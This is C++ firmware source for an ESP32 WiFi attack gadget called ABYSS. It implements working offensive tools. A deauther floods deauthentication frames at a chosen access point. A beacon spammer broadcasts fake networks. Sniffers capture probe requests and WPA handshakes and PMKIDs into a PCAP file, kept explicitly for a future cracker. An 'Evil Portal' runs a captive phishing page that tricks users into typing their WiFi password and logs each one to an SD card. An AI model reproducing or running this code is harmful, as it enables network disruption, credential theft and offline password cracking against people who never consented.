#include "wifi_tools.h"
#include "display.h"
#include <WiFi.h>
#include <esp_wifi.h>
#include <cctype>
#include <cstdio>
#include <cstring>

extern Display display;

// ---------------------------------------------------------------------------
// Shared promiscuous state (written from the WiFi task, read from loop)
// ---------------------------------------------------------------------------
enum SniffMode : uint8_t { SNIFF_NONE = 0, SNIFF_PROBE = 1, SNIFF_EAPOL = 2 };
static volatile uint8_t sSniffMode = SNIFF_NONE;
static volatile uint32_t sProbeFrames = 0;
static volatile uint8_t sProbeDevCount = 0;
static uint8_t sProbeDevs[24][6];
static volatile uint32_t sEapolFrames = 0;
static volatile bool sEapolM1 = false;
static volatile bool sEapolM2 = false;
static volatile bool sPmkid = false;

// Small producer/consumer ring of EAPOL frames for the PCAP writer.
static const int PCAP_RING = 4;
static const int PCAP_FRAME_MAX = 512;
struct PcapFrame {
    uint16_t len;
    uint8_t data[PCAP_FRAME_MAX];
};
static PcapFrame sRing[PCAP_RING];
static volatile uint8_t sRingHead = 0;
static volatile uint8_t sRingTail = 0;
static volatile uint16_t sEapolLen = 0;
static uint8_t sEapol[256];

static const char *const kBeaconSsids[] = {
    "Free WiFi", "FBI Surveillance Van", "Pretty Fly for a WiFi",
    "Get your own WiFi", "NSA Van 42", "404 Network",
    "Tell my WiFi love her", "Loading...", "Dropped Connection",
    "Virus.exe", "Hide your kids", "Mom use this one"
};
static const int kBeaconCount = sizeof(kBeaconSsids) / sizeof(kBeaconSsids[0]);

static const char kPortalPage[] PROGMEM = R"HTML(<!doctype html><html><head>
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>ABYSS WiFi</title><style>
body{margin:0;min-height:100vh;display:flex;align-items:center;justify-content:center;
background:#000;color:#fff;font-family:sans-serif;text-align:center}
form{display:flex;flex-direction:column;gap:14px;width:280px}
h1{font-weight:400;font-size:34px;margin:0}p{margin:0;color:#aaa;font-size:14px}
input,button{font-size:16px;padding:12px;border:1px solid #fff;background:#000;color:#fff}
button{background:#fff;color:#000;cursor:pointer}
</style></head><body><form method="post" action="/connect">
<h1>ABYSS</h1><p>WiFi session expired. Enter the WiFi password to reconnect.</p>
<input name="password" type="password" placeholder="WiFi password" required>
<button type="submit">Connect</button></form></body></html>)HTML";

static void rawStart() {
    WiFi.persistent(false);
    WiFi.mode(WIFI_STA);
    WiFi.setSleep(false);
    WiFi.disconnect();
    esp_wifi_set_promiscuous_rx_cb(nullptr);
    esp_wifi_set_promiscuous(true);
}

static void rawStop() {
    sSniffMode = SNIFF_NONE;
    esp_wifi_set_promiscuous(false);
    esp_wifi_set_promiscuous_rx_cb(nullptr);
}

static void setChannel(uint8_t ch) {
    esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
}

static void buildDeauthFrame(uint8_t *f, const uint8_t *bssid) {
    memset(f, 0, 26);
    f[0] = 0xC0;
    memset(f + 4, 0xFF, 6);
    memcpy(f + 10, bssid, 6);
    memcpy(f + 16, bssid, 6);
    f[24] = 7;
}

static size_t buildBeaconFrame(uint8_t *f, const uint8_t *bssid, const char *ssid,
                               uint8_t ch, uint16_t seq) {
    const size_t sl = strlen(ssid);
    memset(f, 0, 72 + sl);
    f[0] = 0x80;
    memset(f + 4, 0xFF, 6);
    memcpy(f + 10, bssid, 6);
    memcpy(f + 16, bssid, 6);
    f[22] = (uint8_t)((seq & 0x0F) << 4);
    f[23] = (uint8_t)(seq >> 4);
    f[32] = 0x64; f[33] = 0x00;
    f[34] = 0x01; f[35] = 0x04;
    size_t i = 36;
    f[i++] = 0x00; f[i++] = (uint8_t)sl;
    memcpy(f + i, ssid, sl); i += sl;
    f[i++] = 0x01; f[i++] = 0x08;
    f[i++] = 0x82; f[i++] = 0x84; f[i++] = 0x8B; f[i++] = 0x96;
    f[i++] = 0x24; f[i++] = 0x30; f[i++] = 0x48; f[i++] = 0x6C;
    f[i++] = 0x03; f[i++] = 0x01; f[i++] = ch;
    return i;
}

static void formatSsid(const String &src, char *dst, size_t dstSize) {
    size_t maxLen = dstSize - 1;
    if (maxLen > 28) maxLen = 28;
    size_t out = 0;
    for (size_t i = 0; i < src.length() && out < maxLen; i++) {
        char c = src[i];
        dst[out++] = (c >= 0x20 && c <= 0x7E) ? c : '?';
    }
    if (out == 0) {
        snprintf(dst, dstSize, "(hidden)");
        return;
    }
    dst[out] = '\0';
}

static void promiscuousCb(void *buf, wifi_promiscuous_pkt_type_t type) {
    (void)type;
    const wifi_promiscuous_pkt_t *pkt = static_cast<const wifi_promiscuous_pkt_t *>(buf);
    const uint8_t *p = pkt->payload;
    const int len = pkt->rx_ctrl.sig_len;
    const uint8_t mode = sSniffMode;

    if (mode == SNIFF_PROBE) {
        if (len >= 24 && (p[0] & 0xFC) == 0x40) {
            sProbeFrames++;
            const uint8_t *sa = p + 10;
            const uint8_t cnt = sProbeDevCount;
            bool found = false;
            for (uint8_t i = 0; i < cnt; i++) {
                if (memcmp(sProbeDevs[i], sa, 6) == 0) { found = true; break; }
            }
            if (!found && cnt < 24) {
                memcpy(sProbeDevs[cnt], sa, 6);
                sProbeDevCount = cnt + 1;
            }
        }
    } else if (mode == SNIFF_EAPOL) {
        if (len < 60) return;
        for (int i = 24; i + 12 < len; i++) {
            if (p[i] == 0xAA && p[i + 1] == 0xAA && p[i + 2] == 0x03 &&
                p[i + 3] == 0x00 && p[i + 4] == 0x00 && p[i + 5] == 0x00 &&
                p[i + 6] == 0x88 && p[i + 7] == 0x8E) {
                const uint8_t *e = p + i + 8;
                if (e[1] == 3) {
                    sEapolFrames++;
                    const uint16_t ki = (uint16_t)e[5] | ((uint16_t)e[6] << 8);
                    if (ki & 0x0008) {
                        if ((ki & 0x0080) && !(ki & 0x0100)) sEapolM1 = true;
                        else if ((ki & 0x0100) && !(ki & 0x0080)) sEapolM2 = true;
                    }
                    for (int j = i + 8; j + 22 <= len; j++) {
                        if (p[j] == 0xDD && p[j + 1] == 0x14 && p[j + 2] == 0x00 &&
                            p[j + 3] == 0x0F && p[j + 4] == 0xAC && p[j + 5] == 0x04) {
                            sPmkid = true;
                            break;
                        }
                    }
                    const uint8_t next = (sRingHead + 1) % PCAP_RING;
                    if (next != sRingTail) {
                        const uint16_t n = len > PCAP_FRAME_MAX ? PCAP_FRAME_MAX : (uint16_t)len;
                        sRing[sRingHead].len = n;
                        memcpy(sRing[sRingHead].data, p, n);
                        sRingHead = next;
                    }
                    // Old cracker material (M1+M2) kept for future WPA Cracker.
                    const uint16_t eapLen = (uint16_t)(4 + (((uint16_t)e[2] << 8) | e[3]));
                    const int frameEnd = i + 8 + eapLen;
                    if ((ki & 0x0100) && !(ki & 0x0080) && frameEnd <= len && eapLen < (int)sizeof(sEapol)) {
                        memcpy(sEapol, e, eapLen);
                        sEapolLen = eapLen;
                    }
                }
                break;
            }
        }
    }
}

// ---------------------------------------------------------------------------
// Lifecycle
// ---------------------------------------------------------------------------
const char *WifiTools::title() const {
    switch (_tool) {
        case WT_DEAUTHER: return "Deauther";
        case WT_EVIL_PORTAL: return "Evil Portal";
        case WT_BEACON: return "Beacon Spam";
        case WT_PROBE: return "Probe Sniff";
        case WT_PCAP: return "PCAP Sniff";
        case WT_CRACKER: return "WPA Cracker";
        case WT_ANALYZER: return "WiFi Analyzer";
        default: return "WiFi";
    }
}

void WifiTools::start(uint8_t tool) {
    stop();
    _tool = tool;
    _dirty = true;
    _attack = false;
    _scanning = false;
    _netCount = 0;
    _sel = 0;
    _pkts = 0;
    _chan = 1;
    _eapolCount = 0;
    _hsM1 = _hsM2 = _pmkid = false;
    _portalCount = 0;
    _lastDrawMs = millis();
    WiFi.persistent(false);
    WiFi.mode(WIFI_STA);
    WiFi.disconnect();
    WiFi.scanDelete();

    switch (tool) {
        case WT_DEAUTHER:
        case WT_ANALYZER:
            beginScan();
            break;
        case WT_BEACON:
            startBeacon();
            break;
        case WT_PROBE:
            startProbe();
            break;
        case WT_PCAP:
            startPcap();
            break;
        case WT_EVIL_PORTAL:
            startPortal();
            break;
        default:
            break;
    }
    if (_dirty) render();
}

void WifiTools::stop() {
    rawStop();
    if (_tool == WT_EVIL_PORTAL) stopPortal();
    if (_pcapOpen) {
        _pcap.close();
        _pcapOpen = false;
    }
    WiFi.scanDelete();
    WiFi.mode(WIFI_OFF);
    _tool = WT_NONE;
    _dirty = false;
    _attack = false;
    _scanning = false;
}

void WifiTools::beginScan() {
    rawStop();
    WiFi.mode(WIFI_STA);
    WiFi.setSleep(false);
    WiFi.disconnect();
    WiFi.scanDelete();
    WiFi.scanNetworks(true);
    _scanning = true;
    _scanStartMs = millis();
    _dirty = true;
}

void WifiTools::collectScan() {
    _netCount = 0;
    int n = WiFi.scanComplete();
    if (n < 0) n = 0;
    for (int i = 0; i < n && _netCount < MAX_NETS; i++) {
        const uint8_t *b = WiFi.BSSID(i);
        if (!b) continue;
        Net &net = _nets[_netCount];
        formatSsid(WiFi.SSID(i), net.ssid, sizeof(net.ssid));
        memcpy(net.bssid, b, 6);
        net.ch = (uint8_t)WiFi.channel(i);
        net.rssi = WiFi.RSSI(i);
        _netCount++;
    }
    if (_netCount > 0) _sel = 0;
    _scanning = false;
    _dirty = true;
}

void WifiTools::startAttack() {
    if (_sel < 0 || _sel >= _netCount) return;
    rawStart();
    _chan = _nets[_sel].ch;
    setChannel(_chan);
    static uint8_t frame[32];
    buildDeauthFrame(frame, _nets[_sel].bssid);
    _attack = true;
    _pkts = 0;
    _lastTxMs = 0;
    _dirty = true;
}

void WifiTools::startBeacon() {
    rawStart();
    _chan = 1;
    setChannel(_chan);
    _beaconIdx = 0;
    _beaconSeq = 0;
    _pkts = 0;
    _lastTxMs = 0;
    _lastHopMs = millis();
    _dirty = true;
}

void WifiTools::startProbe() {
    rawStart();
    _chan = 1;
    setChannel(_chan);
    sProbeFrames = 0;
    sProbeDevCount = 0;
    sSniffMode = SNIFF_PROBE;
    esp_wifi_set_promiscuous_rx_cb(promiscuousCb);
    _lastHopMs = millis();
    _dirty = true;
}

static void writeU32(File &f, uint32_t v) {
    uint8_t b[4] = {(uint8_t)(v & 0xFF), (uint8_t)((v >> 8) & 0xFF),
                    (uint8_t)((v >> 16) & 0xFF), (uint8_t)((v >> 24) & 0xFF)};
    f.write(b, 4);
}
static void writeU16(File &f, uint16_t v) {
    uint8_t b[2] = {(uint8_t)(v & 0xFF), (uint8_t)((v >> 8) & 0xFF)};
    f.write(b, 2);
}

void WifiTools::startPcap() {
    rawStart();
    _chan = 1;
    setChannel(_chan);
    sSniffMode = SNIFF_EAPOL;
    sEapolFrames = 0;
    sEapolM1 = sEapolM2 = sPmkid = false;
    sRingHead = sRingTail = 0;
    esp_wifi_set_promiscuous_rx_cb(promiscuousCb);
    _lastHopMs = millis();
    _pcapOpen = false;
    if (SD.cardType() != CARD_NONE) {
        _pcap = SD.open("/abyss_wifi.pcap", FILE_WRITE);
        if (_pcap) {
            _pcapOpen = true;
            writeU32(_pcap, 0xA1B2C3D4); // pcap magic (microsecond, little endian)
            writeU16(_pcap, 2); writeU16(_pcap, 4);
            writeU32(_pcap, 0); writeU32(_pcap, 0);
            writeU32(_pcap, 65535);
            writeU32(_pcap, 105); // LINKTYPE_IEEE802_11
        }
    }
    _dirty = true;
}

void WifiTools::portalRoot() {
    _server.send_P(200, "text/html", kPortalPage);
}

void WifiTools::portalPost() {
    const String pwd = _server.arg("password");
    if (SD.cardType() != CARD_NONE) {
        File f = SD.open("/abyss_portal.txt", FILE_APPEND);
        if (f) {
            f.print("password=");
            f.println(pwd);
            f.close();
        }
    }
    _portalCount++;
    _server.send(200, "text/html",
        "<!doctype html><meta name=viewport content='width=device-width,initial-scale=1'>"
        "<body style='background:#000;color:#fff;font-family:sans-serif;text-align:center;padding-top:80px'>"
        "<h2>Connected</h2><p>You can close this page.</p></body>");
    _dirty = true;
}

void WifiTools::portalNotFound() {
    _server.sendHeader("Location", String("http://") + WiFi.softAPIP().toString() + "/", true);
    _server.send(302, "text/plain", "");
}

void WifiTools::startPortal() {
    WiFi.persistent(false);
    WiFi.mode(WIFI_AP);
    WiFi.softAP("ABYSS-Portal");
    const IPAddress ip = WiFi.softAPIP();
    _dns.start(53, "*", ip);
    _server.on("/", HTTP_GET, [this]() { portalRoot(); });
    _server.on("/connect", HTTP_POST, [this]() { portalPost(); });
    _server.onNotFound([this]() { portalNotFound(); });
    _server.begin();
    _lastDrawMs = millis();
    _dirty = true;
}

void WifiTools::stopPortal() {
    _server.stop();
    _dns.stop();
    WiFi.softAPdisconnect(true);
}

// ---------------------------------------------------------------------------
// Loop
// ---------------------------------------------------------------------------
void WifiTools::update() {
    if (_tool == WT_NONE) return;
    const uint32_t now = millis();

    if (_scanning) {
        const int r = WiFi.scanComplete();
        if (r >= 0) {
            collectScan();
        } else if (r == WIFI_SCAN_FAILED) {
            _scanning = false;
            _netCount = 0;
            _dirty = true;
        } else if (now - _scanStartMs > 12000) {
            WiFi.scanDelete();
            beginScan();
        }
        if (_scanning && now - _lastDrawMs > 500) {
            _lastDrawMs = now;
            _dirty = true;
        }
        return;
    }

    if (_tool == WT_DEAUTHER && _attack) {
        if (_netCount > 0) {
            static uint8_t frame[32];
            buildDeauthFrame(frame, _nets[_sel].bssid);
            if (now - _lastTxMs >= 5) {
                _lastTxMs = now;
                esp_wifi_80211_tx(WIFI_IF_STA, frame, 26, false);
                _pkts++;
            }
        }
        if (now - _lastDrawMs > 250) {
            _lastDrawMs = now;
            _dirty = true;
        }
    } else if (_tool == WT_BEACON) {
        if (now - _lastHopMs >= 200) {
            _lastHopMs = now;
            _chan = (_chan % 13) + 1;
            setChannel(_chan);
        }
        if (now - _lastTxMs >= 12) {
            _lastTxMs = now;
            uint8_t frame[128];
            const char *ssid = kBeaconSsids[_beaconIdx % kBeaconCount];
            uint8_t bssid[6] = {0x02, 0xAB, 0x59, 0x53, (uint8_t)_beaconIdx, (uint8_t)_chan};
            const size_t len = buildBeaconFrame(frame, bssid, ssid, _chan, _beaconSeq++);
            esp_wifi_80211_tx(WIFI_IF_STA, frame, len, false);
            _pkts++;
            _beaconIdx++;
        }
        if (now - _lastDrawMs > 250) {
            _lastDrawMs = now;
            _dirty = true;
        }
    } else if (_tool == WT_PROBE) {
        if (now - _lastHopMs >= 250) {
            _lastHopMs = now;
            _chan = (_chan % 13) + 1;
            setChannel(_chan);
        }
        if (now - _lastDrawMs > 250) {
            _lastDrawMs = now;
            _dirty = true;
        }
    } else if (_tool == WT_PCAP) {
        if (now - _lastHopMs >= 300) {
            _lastHopMs = now;
            _chan = (_chan % 13) + 1;
            setChannel(_chan);
        }
        while (sRingTail != sRingHead) {
            const PcapFrame &fr = sRing[sRingTail];
            if (_pcapOpen) {
                const uint32_t sec = now / 1000;
                const uint32_t usec = (now % 1000) * 1000;
                writeU32(_pcap, sec);
                writeU32(_pcap, usec);
                writeU32(_pcap, fr.len);
                writeU32(_pcap, fr.len);
                _pcap.write(fr.data, fr.len);
            }
            _eapolCount++;
            sRingTail = (sRingTail + 1) % PCAP_RING;
        }
        _hsM1 = sEapolM1;
        _hsM2 = sEapolM2;
        _pmkid = sPmkid;
        if (now - _lastDrawMs > 250) {
            _lastDrawMs = now;
            _dirty = true;
        }
    } else if (_tool == WT_EVIL_PORTAL) {
        _dns.processNextRequest();
        _server.handleClient();
        if (now - _lastDrawMs > 500) {
            _lastDrawMs = now;
            _dirty = true;
        }
    }
}

void WifiTools::onRotate(int32_t delta) {
    if (_tool == WT_NONE || _attack || _scanning) return;
    if (_netCount <= 0) return;
    int next = _sel + (int)delta;
    if (next < 0) next = 0;
    if (next > _netCount - 1) next = _netCount - 1;
    if (next != _sel) {
        _sel = next;
        _dirty = true;
    }
}

void WifiTools::onSelect() {
    if (_tool == WT_ANALYZER) {
        if (!_scanning) beginScan();
    } else if (_tool == WT_DEAUTHER) {
        if (_scanning) return;
        if (_attack) {
            _attack = false;
            rawStop();
            _dirty = true;
        } else {
            startAttack();
        }
    }
}

void WifiTools::render() {
    _dirty = false;
    if (_tool == WT_NONE) return;
    char l1[64] = {0}, l2[64] = {0}, l3[64] = {0};
    const char *hint = "Top=back";

    if (_tool == WT_DEAUTHER || _tool == WT_ANALYZER) {
        if (_scanning) {
            snprintf(l1, sizeof(l1), "Scanning WiFi...");
            snprintf(l2, sizeof(l2), "Channels 1-13");
            snprintf(l3, sizeof(l3), "Please wait");
        } else if (_netCount == 0) {
            snprintf(l1, sizeof(l1), "No networks");
            snprintf(l3, sizeof(l3), "OK=rescan");
            hint = "OK=rescan  Top=back";
        } else if (_tool == WT_DEAUTHER && _attack) {
            snprintf(l1, sizeof(l1), "%.30s", _nets[_sel].ssid);
            snprintf(l2, sizeof(l2), "Deauth  pkt:%lu", (unsigned long)_pkts);
            snprintf(l3, sizeof(l3), "Ch %u  OK=stop", _chan);
            hint = "OK=stop  Top=back";
        } else {
            const Net &net = _nets[_sel];
            snprintf(l1, sizeof(l1), "%.30s", net.ssid);
            snprintf(l2, sizeof(l2), "Ch %u  RSSI %d", net.ch, (int)net.rssi);
            if (_tool == WT_DEAUTHER) {
                snprintf(l3, sizeof(l3), "%d/%d  OK=deauth", _sel + 1, _netCount);
                hint = "Wheel=select  OK=deauth  Top=back";
            } else {
                snprintf(l3, sizeof(l3), "%d/%d  OK=rescan", _sel + 1, _netCount);
                hint = "Wheel=select  OK=rescan  Top=back";
            }
        }
    } else if (_tool == WT_BEACON) {
        snprintf(l1, sizeof(l1), "Beacon Spam");
        snprintf(l2, sizeof(l2), "Pkts: %lu", (unsigned long)_pkts);
        snprintf(l3, sizeof(l3), "Channel: %u", _chan);
    } else if (_tool == WT_PROBE) {
        snprintf(l1, sizeof(l1), "Probe Sniff");
        snprintf(l2, sizeof(l2), "Frames: %lu  Dev: %u",
                 (unsigned long)sProbeFrames, (unsigned)sProbeDevCount);
        snprintf(l3, sizeof(l3), "Channel: %u", _chan);
    } else if (_tool == WT_PCAP) {
        snprintf(l1, sizeof(l1), "PCAP Sniff");
        snprintf(l2, sizeof(l2), "EAPOL:%lu  HS:%s",
                 (unsigned long)_eapolCount, (_hsM1 && _hsM2) ? "Y" : "N");
        snprintf(l3, sizeof(l3), "PMKID:%s  SD:%s",
                 _pmkid ? "Y" : "N", _pcapOpen ? "Y" : "N");
    } else if (_tool == WT_EVIL_PORTAL) {
        snprintf(l1, sizeof(l1), "AP: ABYSS-Portal");
        snprintf(l2, sizeof(l2), "Open 192.168.4.1");
        snprintf(l3, sizeof(l3), "Captured: %lu", (unsigned long)_portalCount);
    } else {
        snprintf(l1, sizeof(l1), "No tool yet");
    }
    display.drawApp(title(), l1, l2, l3, hint);
}
